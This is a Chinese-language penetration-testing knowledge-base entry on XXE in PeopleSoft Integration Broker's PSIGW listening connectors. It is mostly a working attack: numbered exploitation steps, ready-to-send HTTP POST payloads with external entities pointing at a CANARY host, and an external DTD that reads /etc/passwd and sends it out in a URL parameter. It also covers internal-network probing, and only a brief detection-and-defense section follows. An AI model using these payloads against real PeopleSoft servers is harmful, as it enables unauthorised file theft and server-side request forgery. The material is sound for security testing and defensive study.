---
id: web-generic-xxe-peoplesoft-psigw-listening-connectors
title: PeopleSoft PSIGW XXE：HttpListeningConnector 与 PeopleSoftServiceListeningConnector 解析外部实体
type: scenario
domain: web
path: web/generic/xxe
technique: peoplesoft-psigw-listening-connector-xxe
tags:
- peoplesoft
- psigw
- xxe
- oob
- ssrf
- httplisteningconnector
- internal-service
- canary
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V952
  verified_at: '2026-11-18T04:46:43+08:00'
  notes: 已对照原文核对：HttpListeningConnector 的 IBRequest/ExternalOperationName 外部实体与 PeopleSoftServiceListeningConnector 的 PUBLIC DTD payload 均与原文一致；原文只给 canary payload、未给版本区间，OOB 文件外带为通用 XXE 扩展并标注。未复现。
url: /docs/web/generic/xxe/web-generic-xxe-peoplesoft-psigw-listening-connectors/
draft: false
kb_aliases:
- PeopleSoft XXE
- PSIGW XXE
- HttpListeningConnector
- PeopleSoftServiceListeningConnector
- IBRequest XXE
- PeopleSoft SSRF canary
---

## 一句话结论

PeopleSoft Integration Broker 的 PSIGW 提供两个 HTTP 监听端点 `HttpListeningConnector` 与 `PeopleSoftServiceListeningConnector`，它们把请求体 XML 直接交给解析器且未禁用外部实体；提交带外部实体/外部 DTD 的 XML 即可让服务端请求攻击者地址或读取本地文件，形成 OOB XXE，也常被用作盲 SSRF 的 canary（证明能访问 PeopleSoft 且其能出网）。

## 原理

- PSIGW（PeopleSoft Integration Gateway）负责接收外部系统发来的 Integration Broker 消息。`HttpListeningConnector` 接收 `IBRequest` 形式的 XML 并解析其中的 `ExternalOperationName` 等字段；`PeopleSoftServiceListeningConnector` 同样解析请求体 XML。
- 解析器默认允许 DOCTYPE 与外部实体：`<!ENTITY x SYSTEM "http://CANARY">` 在解析 `&x;` 时会向该 URL 发起请求；`<!DOCTYPE a PUBLIC "-//B/A/EN" "http://CANARY">` 会拉取外部 DTD。攻击者由此获得一个服务端请求原语。
- 经典 OOB XXE：攻击者托管外部 DTD，在其中定义参数实体读取 `file:///etc/passwd` 等本地文件，并把内容拼进发往 canary 的 URL 或请求体中，从而外带数据。因为响应可能不包含解析结果，OOB 是主要利用方式。
- 为什么能当 canary：请求由 PeopleSoft 服务器进程发出，canary 收到即证明 PeopleSoft 可达、解析器开启且服务可出网；即使只能盲打，也能确认内网资产与后续 XXE/SSRF 可能性。
- 该漏洞与具体 PeopleSoft 版本/是否启用外部实体有关；原文只给出端点与 payload，未给版本区间。

## 触发条件

- PeopleSoft PSIGW 的监听连接器对攻击者可达（通常 80/443）。
- 目标 XML 解析器未禁用 DOCTYPE/外部实体（默认配置常见）。
- 目标能出网到攻击者 canary（用于 OOB 外带）；纯内网场景可改用外部 DTD 打内网服务作为 canary。
- 需要能向 `/PSIGW/HttpListeningConnector` 或 `/PSIGW/PeopleSoftServiceListeningConnector` 发送 POST XML。

## 利用步骤

1. 向 `HttpListeningConnector` POST 一个最小 IBRequest，其中 `ExternalOperationName` 使用外部实体 `&x;`，实体指向 canary；观察 canary 的 DNS/HTTP 请求。
2. 向 `PeopleSoftServiceListeningConnector` POST 带外部 DTD 的 DOCTYPE（PUBLIC/SYSTEM 指向 canary），确认第二条路径同样触发。
3. 在攻击者服务器上放置外部 DTD，定义参数实体读取目标本地文件，并把内容拼进请求 URL（如 `http://CANARY/?d=%file;`）。
4. 提交引用该外部 DTD 的 XML，解析器拉取 DTD 并展开实体，文件内容随请求到达 canary。
5. 对无出网目标，把外部 DTD 指向内网服务地址，用错误/时延判断内部可达性。

## PoC

```http
POST /PSIGW/HttpListeningConnector HTTP/1.1
Host: target
Content-Type: application/xml

<?xml version="1.0"?>
<!DOCTYPE IBRequest [
<!ENTITY x SYSTEM "http://CANARY">
]>
<IBRequest>
  <ExternalOperationName>&x;</ExternalOperationName>
  <OperationType/>
  <From><RequestingNode/><Password/><OrigUser/><OrigNode/><OrigProcess/><OrigTimeStamp/></From>
  <To><FinalDestination/><DestinationNode/><SubChannel/></To>
  <ContentSections><ContentSection><NonRepudiation/><MessageVersion/><Data><![CDATA[message]]></Data></ContentSection></ContentSections>
</IBRequest>
```

```http
POST /PSIGW/PeopleSoftServiceListeningConnector HTTP/1.1
Host: target
Content-Type: application/xml

<!DOCTYPE a PUBLIC "-//B/A/EN" "http://CANARY">
```

外部 DTD 外带文件的最小骨架：

```text
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://CANARY/?d=%file;'>">
%eval;
%exfil;
```

## 变体与关联

- 变体：只确认 XXE 存在时用外部实体直接请求 canary；要读文件时用外部 DTD + 参数实体，注意 XML 特殊字符需 CDATA/编码处理。
- 变体：把两个监听连接器分别作为 canary，任一触发即可证明 PeopleSoft 可达与出网。
- 关联：[[web-generic-xxe-oob-exfil]]——盲 XXE OOB 外带的通用方法；[[web-generic-xxe-cdata-parameter-entity-wrap]]——文件含特殊字符时的 CDATA 包裹。
- 关联：[[web-generic-ssrf-internal-service-canary-endpoint-catalog]]——PeopleSoft 在 canary 端点库中的位置；[[web-generic-ssrf-blind-canary-sidechannel-internal-host-discovery]]——盲 SSRF 判定。
- 边界：解析器禁用外部实体、PSIGW 未部署/被网关限制、目标不能出网且无法访问内网 canary 时失效。

## 检测与防御

- 检测：PSIGW 请求体包含 DOCTYPE/ENTITY/外部 DTD；PeopleSoft 进程向外部域名发起请求；解析错误日志中出现外部实体地址。
- 防御：XML 解析器禁用 DOCTYPE 与外部实体（`disallow-doctype-decl`、`external-general-entities=false`、`external-parameter-entities=false`）；PSIGW 仅对内网可信来源开放；统一出站代理与白名单；升级 PeopleSoft 补丁。
